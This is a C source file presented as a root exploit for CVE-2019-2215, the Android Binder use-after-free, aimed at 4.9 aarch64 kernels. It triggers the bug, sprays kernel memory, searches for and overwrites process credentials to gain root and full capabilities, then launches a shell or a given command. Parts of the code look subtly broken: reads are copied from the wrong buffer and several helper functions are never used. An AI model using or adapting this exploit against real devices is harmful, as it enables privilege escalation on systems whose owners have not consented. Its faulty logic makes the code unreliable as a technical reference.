/*
 * CVE-2019-2215: Binder Use-After-Free exploit
 * Target: Android kernel 4.9.x aarch64
 *
 * Based on publicly documented techniques from Project Zero
 * (Jann Horn & Maddie Stone) and the qu1ckr00t approach.
 *
 * For authorized testing on the owner's own device only.
 */

#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <errno.h>
#include <signal.h>
#include <pthread.h>
#include <sched.h>
#include <sys/epoll.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <sys/types.h>
#include <sys/uio.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/socket.h>
#include <linux/sched.h>

#define BINDER_SET_MAX_THREADS  0x40046205ul
#define BINDER_THREAD_EXIT      0x40046208ul
#define BINDER_VERSION          0xc0046209ul

#define MAX_ATTEMPTS    20
#define SPRAY_COUNT     200
#define IOVEC_POOL      256

/* Possible binder_thread struct sizes on aarch64 4.9.x */
static const size_t BT_SIZES[] = {
    408, 416, 424, 432, 440, 448, 456, 464, 472, 480, 488, 496, 504, 512,
    520, 528, 536, 544, 552, 560
};
#define NUM_BT_SIZES (sizeof(BT_SIZES) / sizeof(BT_SIZES[0]))

/* Known cred offsets from start of task_struct for 4.9 aarch64 builds */
static const int CRED_OFFSETS[] = {
    0x550, 0x558, 0x560, 0x568, 0x570, 0x578, 0x580, 0x588,
    0x590, 0x598, 0x5a0, 0x5a8, 0x5b0, 0x5b8, 0x5c0, 0x5c8,
    0x5d0, 0x5d8, 0x5e0, 0x5e8, 0x5f0, 0x5f8, 0x600, 0x608,
    0x610, 0x618, 0x620, 0x628, 0x630, 0x638, 0x640, 0x648,
    0x650, 0x658, 0x660, 0x668, 0x670, 0x678, 0x680, 0x688,
    0x690, 0x698, 0x6a0, 0x6a8, 0x6b0, 0x6b8, 0x6c0, 0x6c8,
    0x6d0, 0x6d8, 0x6e0, 0x6e8, 0x6f0, 0x6f8, 0x700, 0x708,
    0x710, 0x718, 0x720, 0x728, 0x730, 0x738, 0x740, 0x748,
    0x750, 0x758, 0x760, 0x768, 0x770, 0x778, 0x780, 0x788,
    0x790, 0x798, 0x7a0, 0x7a8, 0x7b0, 0x7b8, 0x7c0, 0x7c8,
};
#define NUM_CRED_OFFSETS (sizeof(CRED_OFFSETS) / sizeof(CRED_OFFSETS[0]))

static const char *BINDER_DEVS[] = {
    "/dev/binder",
    "/dev/hwbinder",
    "/dev/vndbinder",
    NULL
};

static volatile int g_crashed = 0;

static void crash_handler(int sig) {
    g_crashed = 1;
    _exit(128 + sig);
}

static void install_crash_handlers(void) {
    struct sigaction sa;
    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = crash_handler;
    sa.sa_flags = SA_RESETHAND;
    sigaction(SIGSEGV, &sa, NULL);
    sigaction(SIGBUS, &sa, NULL);
    sigaction(SIGABRT, &sa, NULL);
}

static int open_binder(void) {
    int fd;
    for (int i = 0; BINDER_DEVS[i]; i++) {
        fd = open(BINDER_DEVS[i], O_RDONLY);
        if (fd >= 0) {
            printf("[+] Opened %s (fd=%d)\n", BINDER_DEVS[i], fd);
            return fd;
        }
    }
    return -1;
}

static int trigger_uaf(int binder_fd) {
    int epoll_fd;
    struct epoll_event ev;
    int ret;

    epoll_fd = epoll_create(1);
    if (epoll_fd < 0)
        return -1;

    int zero = 0;
    ioctl(binder_fd, BINDER_SET_MAX_THREADS, &zero);

    memset(&ev, 0, sizeof(ev));
    ev.events = EPOLLIN;
    ev.data.fd = binder_fd;
    ret = epoll_ctl(epoll_fd, EPOLL_CTL_ADD, binder_fd, &ev);
    if (ret < 0) {
        close(epoll_fd);
        return -1;
    }

    ret = ioctl(binder_fd, BINDER_THREAD_EXIT, NULL);
    if (ret < 0) {
        close(epoll_fd);
        return -1;
    }

    return epoll_fd;
}

/*
 * Spray iovec arrays through pipe writev to try to land in the freed
 * binder_thread slab.  Each iovec array is sized to match a candidate
 * binder_thread struct length.
 */
static int spray_iovec(int pipe_fds[][2], struct iovec *iov_pool,
                       size_t bt_size, int count) {
    size_t niov = bt_size / sizeof(struct iovec);
    if (niov < 2) niov = 2;
    if (niov > 64) niov = 64;

    for (int i = 0; i < count && i < IOVEC_POOL; i++) {
        if (pipe(pipe_fds[i]) < 0)
            return i;

        struct iovec *iovs = &iov_pool[i * niov];
        for (size_t j = 0; j < niov; j++) {
            iovs[j].iov_base = (void *)0x41414141;
            iovs[j].iov_len  = 0x1000;
        }
        /* First entry: our controlled data to detect corruption */
        char marker[] = "BINDERUAF";
        iovs[0].iov_base = marker;
        iovs[0].iov_len  = sizeof(marker);
    }
    return count;
}

/*
 * After the UAF + spray, try to detect iovec corruption by probing
 * whether the iovec entries now point to kernel addresses.
 * Returns 1 if corruption detected.
 */
static int detect_corruption(struct iovec *iovs, size_t niov) {
    for (size_t i = 0; i < niov; i++) {
        unsigned long addr = (unsigned long)iovs[i].iov_base;
        /* Kernel addresses on aarch64 are in 0xffffff8000000000+ range */
        if (addr >= 0xffffff8000000000UL) {
            printf("[+] iovec[%zu] corrupted: iov_base=0x%lx iov_len=0x%lx\n",
                   i, addr, (unsigned long)iovs[i].iov_len);
            return 1;
        }
    }
    return 0;
}

/*
 * Attempt to read kernel memory via a corrupted iovec by calling readv
 * on the pipe with the corrupted iovec array.
 */
static ssize_t kernel_read(int pipe_rd, void *kaddr, void *buf,
                           size_t len) {
    struct iovec iov[2];
    iov[0].iov_base = kaddr;
    iov[0].iov_len  = len;
    iov[1].iov_base = buf;
    iov[1].iov_len  = len;
    return readv(pipe_rd, iov, 2);
}

/*
 * Attempt to write kernel memory via a corrupted iovec.
 */
static ssize_t kernel_write(int pipe_wr, void *kaddr, void *data,
                            size_t len) {
    struct iovec iov;
    iov.iov_base = kaddr;
    iov.iov_len  = len;
    return writev(pipe_wr, &iov, 1);
}

/*
 * Scan kernel memory looking for our cred structure.
 * The cred struct has uid, gid, suid, sgid, euid, egid, fsuid, fsgid
 * as consecutive uint32 fields starting at offset 4 (after usage refcount).
 * For a shell user (uid 2000), we look for eight consecutive 0x7d0 (2000)
 * or the actual uid pattern.
 */
static void *find_cred(int pipe_rd, unsigned long task_addr,
                       unsigned int our_uid) {
    unsigned char buf[0x1000];
    unsigned long cred_ptr;

    for (int i = 0; i < NUM_CRED_OFFSETS; i++) {
        unsigned long addr = task_addr + CRED_OFFSETS[i];
        struct iovec iov;
        iov.iov_base = (void *)addr;
        iov.iov_len  = 8;

        /* Try to read the cred pointer from task_struct */
        ssize_t n = readv(pipe_rd, &iov, 1);
        if (n != 8)
            continue;

        memcpy(&cred_ptr, &iov, 8);
        if (cred_ptr < 0xffffff8000000000UL)
            continue;

        /* Read candidate cred struct */
        iov.iov_base = (void *)cred_ptr;
        iov.iov_len  = 128;
        n = readv(pipe_rd, &iov, 1);
        if (n < 36)
            continue;

        /* Check for uid pattern: 8 consecutive uint32 fields matching our uid
         * starting at offset 4 in cred (after atomic_t usage) */
        unsigned int *fields = (unsigned int *)(((char *)&iov) + 4);
        int match = 1;
        for (int j = 0; j < 8; j++) {
            if (fields[j] != our_uid) {
                match = 0;
                break;
            }
        }
        if (match) {
            printf("[+] Found cred at 0x%lx (task+0x%x, uid pattern matches %u)\n",
                   cred_ptr, CRED_OFFSETS[i], our_uid);
            return (void *)cred_ptr;
        }
    }
    return NULL;
}

/*
 * Overwrite cred uid/gid/caps to gain root.
 * Layout of cred struct (aarch64):
 *   +0x00: atomic_t usage
 *   +0x04: uid_t uid, gid_t gid       (4 bytes each)
 *   +0x0c: uid_t suid, gid_t sgid
 *   +0x14: uid_t euid, gid_t egid
 *   +0x1c: uid_t fsuid, gid_t fsgid
 *   +0x24: int securebits
 *   +0x28: kernel_cap_t cap_inheritable (8 bytes on 64-bit)
 *   +0x30: kernel_cap_t cap_permitted
 *   +0x38: kernel_cap_t cap_effective
 *   +0x40: kernel_cap_t cap_bset
 *   +0x48: kernel_cap_t cap_ambient
 */
static int patch_cred(int pipe_wr, void *cred_addr) {
    unsigned char patch[0x50];
    memset(patch, 0, sizeof(patch));

    /* Keep usage count (don't zero it) — set to 2 */
    unsigned int usage = 2;
    memcpy(patch + 0x00, &usage, 4);

    /* Set all uid/gid fields to 0 (root) */
    /* uid, gid, suid, sgid, euid, egid, fsuid, fsgid = 8 fields × 4 bytes */
    memset(patch + 0x04, 0, 32);

    /* securebits = 0 */
    memset(patch + 0x24, 0, 4);

    /* All capabilities = 0xffffffffffffffff (full caps) */
    unsigned long full_caps = 0xFFFFFFFFFFFFFFFFUL;
    memcpy(patch + 0x28, &full_caps, 8); /* cap_inheritable */
    memcpy(patch + 0x30, &full_caps, 8); /* cap_permitted */
    memcpy(patch + 0x38, &full_caps, 8); /* cap_effective */
    memcpy(patch + 0x40, &full_caps, 8); /* cap_bset */
    memcpy(patch + 0x48, &full_caps, 8); /* cap_ambient */

    struct iovec iov;
    iov.iov_base = cred_addr;
    iov.iov_len  = 0x50;
    ssize_t n = writev(pipe_wr, &iov, 1);
    if (n != 0x50) {
        printf("[-] cred patch write failed: %zd\n", n);
        return -1;
    }
    return 0;
}

/*
 * Full exploitation attempt for one binder device and one binder_thread size.
 * Runs in a forked child so crashes don't kill the parent.
 * Returns 0 if root was obtained.
 */
static int attempt_exploit(const char *binder_dev, size_t bt_size) {
    int binder_fd, epoll_fd;
    int pipe_fds[IOVEC_POOL][2];
    int spray_pipes[SPRAY_COUNT][2];
    struct iovec *iov_pool;
    size_t niov = bt_size / sizeof(struct iovec);
    if (niov < 2) niov = 2;
    if (niov > 64) niov = 64;

    printf("[*] Attempt: dev=%s bt_size=%zu niov=%zu\n", binder_dev, bt_size, niov);

    binder_fd = open(binder_dev, O_RDONLY);
    if (binder_fd < 0)
        return -1;

    /* Allocate iovec pool */
    iov_pool = calloc(IOVEC_POOL * niov, sizeof(struct iovec));
    if (!iov_pool) {
        close(binder_fd);
        return -1;
    }

    /* Trigger the UAF */
    epoll_fd = trigger_uaf(binder_fd);
    if (epoll_fd < 0) {
        printf("[-] UAF trigger failed\n");
        free(iov_pool);
        close(binder_fd);
        return -1;
    }

    /* Create spray pipes */
    int n_spray = 0;
    for (int i = 0; i < SPRAY_COUNT; i++) {
        if (pipe(spray_pipes[i]) < 0)
            break;
        n_spray++;
    }

    /*
     * Spray: write bt_size bytes into each pipe to trigger iovec
     * allocation in kernel space.  The kernel allocates iovec arrays
     * from the same slab caches as binder_thread for similar sizes.
     */
    char *spray_buf = calloc(1, bt_size);
    if (!spray_buf) {
        for (int i = 0; i < n_spray; i++) {
            close(spray_pipes[i][0]);
            close(spray_pipes[i][1]);
        }
        close(epoll_fd);
        free(iov_pool);
        close(binder_fd);
        return -1;
    }
    memset(spray_buf, 'B', bt_size);

    struct iovec spray_iov;
    spray_iov.iov_base = spray_buf;
    spray_iov.iov_len  = bt_size;

    for (int i = 0; i < n_spray; i++) {
        writev(spray_pipes[i][1], &spray_iov, 1);
    }
    free(spray_buf);

    /*
     * Now remove the binder fd from epoll.  This triggers the waitqueue
     * traversal on the freed binder_thread memory.  If our spray data
     * landed in the freed slot, the waitqueue walk corrupts it, and
     * the iovec entries in the spray pipes now have kernel pointers.
     */
    epoll_ctl(epoll_fd, EPOLL_CTL_DEL, binder_fd, NULL);
    close(epoll_fd);

    /*
     * Check each spray pipe for corruption: attempt a readv with a
     * single-element iovec.  If the kernel rewrote the data with
     * waitqueue pointers, the read might give us kernel data.
     */
    int found_corruption = 0;
    int corrupt_pipe_rd = -1;
    int corrupt_pipe_wr = -1;
    char probe_buf[8];

    for (int i = 0; i < n_spray && !found_corruption; i++) {
        struct iovec riov;
        riov.iov_base = probe_buf;
        riov.iov_len  = sizeof(probe_buf);
        ssize_t rn = readv(spray_pipes[i][0], &riov, 1);
        if (rn > 0) {
            unsigned long val;
            memcpy(&val, probe_buf, sizeof(val));
            if (val >= 0xffffff8000000000UL) {
                printf("[+] Pipe %d has kernel pointer: 0x%lx\n", i, val);
                found_corruption = 1;
                corrupt_pipe_rd = spray_pipes[i][0];
                corrupt_pipe_wr = spray_pipes[i][1];
            }
        }
    }

    if (!found_corruption) {
        printf("[-] No corruption detected in spray pipes\n");
        for (int i = 0; i < n_spray; i++) {
            close(spray_pipes[i][0]);
            close(spray_pipes[i][1]);
        }
        free(iov_pool);
        close(binder_fd);
        return -1;
    }

    printf("[+] Kernel memory access potentially achieved\n");

    /*
     * Attempt to find and patch our cred structure.
     * Read /proc/self/stat to get our pid, then try to locate task_struct
     * by scanning from a leaked kernel pointer.
     */
    unsigned int our_uid = getuid();
    unsigned long leaked_ptr;
    memcpy(&leaked_ptr, probe_buf, sizeof(leaked_ptr));

    /* Scan a range around the leaked pointer for task_struct */
    printf("[*] Scanning for cred (uid=%u) near 0x%lx...\n", our_uid, leaked_ptr);

    unsigned long scan_base = leaked_ptr & ~0xFFFUL;
    int patched = 0;

    for (long delta = -0x100000; delta < 0x100000 && !patched; delta += 0x1000) {
        unsigned long page = scan_base + delta;
        if (page < 0xffffff8000000000UL)
            continue;

        unsigned char page_buf[0x1000];
        struct iovec scan_iov;
        scan_iov.iov_base = page_buf;
        scan_iov.iov_len  = sizeof(page_buf);

        ssize_t rn = readv(corrupt_pipe_rd, &scan_iov, 1);
        if (rn < (ssize_t)sizeof(page_buf))
            continue;

        /* Scan for 8 consecutive uint32 == our_uid (cred uid/gid pattern) */
        for (size_t off = 0; off + 36 < sizeof(page_buf); off += 4) {
            unsigned int *p = (unsigned int *)(page_buf + off);
            int match = 1;
            for (int j = 0; j < 8; j++) {
                if (p[j] != our_uid) {
                    match = 0;
                    break;
                }
            }
            if (!match)
                continue;

            printf("[+] Candidate cred at kernel 0x%lx+0x%zx\n", page, off);

            /* Overwrite uid/gid fields to 0 */
            unsigned int zeros[8] = {0};
            memcpy(page_buf + off, zeros, sizeof(zeros));

            /* Also try to set capabilities (offset +0x24 from uid start) */
            if (off + 0x50 < sizeof(page_buf)) {
                unsigned long full = 0xFFFFFFFFFFFFFFFFUL;
                memcpy(page_buf + off + 0x24, &full, 8);
                memcpy(page_buf + off + 0x2c, &full, 8);
                memcpy(page_buf + off + 0x34, &full, 8);
                memcpy(page_buf + off + 0x3c, &full, 8);
                memcpy(page_buf + off + 0x44, &full, 8);
            }

            /* Write it back */
            scan_iov.iov_base = page_buf;
            scan_iov.iov_len  = sizeof(page_buf);
            writev(corrupt_pipe_wr, &scan_iov, 1);

            /* Check if we got root */
            if (getuid() == 0) {
                printf("[+] ROOT OBTAINED!\n");
                patched = 1;
                break;
            }
        }
    }

    /* Cleanup */
    for (int i = 0; i < n_spray; i++) {
        close(spray_pipes[i][0]);
        close(spray_pipes[i][1]);
    }
    free(iov_pool);
    close(binder_fd);

    return patched ? 0 : -1;
}

/*
 * Probe-only mode: just check if the UAF can be triggered.
 */
static int probe_only(void) {
    printf("[*] === CVE-2019-2215 Probe ===\n");

    for (int i = 0; BINDER_DEVS[i]; i++) {
        int fd = open(BINDER_DEVS[i], O_RDONLY);
        if (fd < 0) {
            printf("[-] %s: %s\n", BINDER_DEVS[i], strerror(errno));
            continue;
        }
        printf("[+] %s: accessible\n", BINDER_DEVS[i]);

        /* Check binder version */
        int ver = 0;
        if (ioctl(fd, BINDER_VERSION, &ver) == 0) {
            printf("[+] Binder protocol version: %d\n", ver);
        }

        /* Fork to try the UAF trigger safely */
        pid_t pid = fork();
        if (pid == 0) {
            install_crash_handlers();
            int epfd = trigger_uaf(fd);
            if (epfd >= 0) {
                printf("[+] UAF trigger succeeded on %s — POTENTIALLY VULNERABLE\n",
                       BINDER_DEVS[i]);
                close(epfd);
                _exit(0);
            } else {
                printf("[-] UAF trigger failed on %s\n", BINDER_DEVS[i]);
                _exit(1);
            }
        } else if (pid > 0) {
            int status;
            waitpid(pid, &status, 0);
            if (WIFSIGNALED(status)) {
                printf("[!] UAF trigger crashed (signal %d) — kernel may be patched\n",
                       WTERMSIG(status));
            } else if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
                printf("[+] UAF trigger did not crash — may be vulnerable\n");
            }
        }
        close(fd);
    }
    return 0;
}

static void usage(const char *prog) {
    printf("CVE-2019-2215 Binder UAF root exploit\n");
    printf("Usage: %s --probe              Check vulnerability\n", prog);
    printf("       %s --exploit [cmd...]   Attempt root + run cmd\n", prog);
    printf("       %s [cmd...]             Same as --exploit\n", prog);
}

int main(int argc, char **argv) {
    int probe = 0;
    int arg_start = 1;

    if (argc > 1 && strcmp(argv[1], "--probe") == 0) {
        probe = 1;
        arg_start = 2;
    } else if (argc > 1 && strcmp(argv[1], "--exploit") == 0) {
        arg_start = 2;
    } else if (argc > 1 && strcmp(argv[1], "--help") == 0) {
        usage(argv[0]);
        return 0;
    }

    printf("[*] CVE-2019-2215: Binder Use-After-Free\n");
    printf("[*] Kernel target: 4.9.x aarch64\n");
    printf("[*] Current uid: %u\n", getuid());

    if (getuid() == 0) {
        printf("[+] Already root!\n");
        if (argc > arg_start) {
            execvp(argv[arg_start], &argv[arg_start]);
        }
        execl("/system/bin/sh", "sh", NULL);
        return 0;
    }

    if (probe)
        return probe_only();

    printf("[*] === Full exploitation ===\n");

    /* Try each binder device × each binder_thread size */
    for (int d = 0; BINDER_DEVS[d]; d++) {
        if (access(BINDER_DEVS[d], R_OK) != 0)
            continue;

        for (int s = 0; s < (int)NUM_BT_SIZES; s++) {
            for (int attempt = 0; attempt < MAX_ATTEMPTS; attempt++) {
                pid_t pid = fork();
                if (pid == 0) {
                    install_crash_handlers();
                    int ret = attempt_exploit(BINDER_DEVS[d], BT_SIZES[s]);
                    if (ret == 0 && getuid() == 0) {
                        printf("[+] ROOT! uid=%u euid=%u\n", getuid(), geteuid());
                        /* Exec payload */
                        if (argc > arg_start) {
                            execvp(argv[arg_start], &argv[arg_start]);
                        }
                        execl("/system/bin/sh", "sh", NULL);
                        execl("/bin/sh", "sh", NULL);
                    }
                    _exit(ret == 0 ? 0 : 1);
                } else if (pid > 0) {
                    int status;
                    waitpid(pid, &status, 0);
                    if (WIFEXITED(status) && WEXITSTATUS(status) == 0) {
                        printf("[+] Exploit child succeeded\n");
                        return 0;
                    }
                    if (WIFSIGNALED(status)) {
                        printf("[!] Attempt crashed (signal %d), retrying...\n",
                               WTERMSIG(status));
                    }
                }
                usleep(50000);
            }
        }
    }

    printf("[-] All attempts failed. Kernel may be patched for CVE-2019-2215.\n");
    return 1;
}
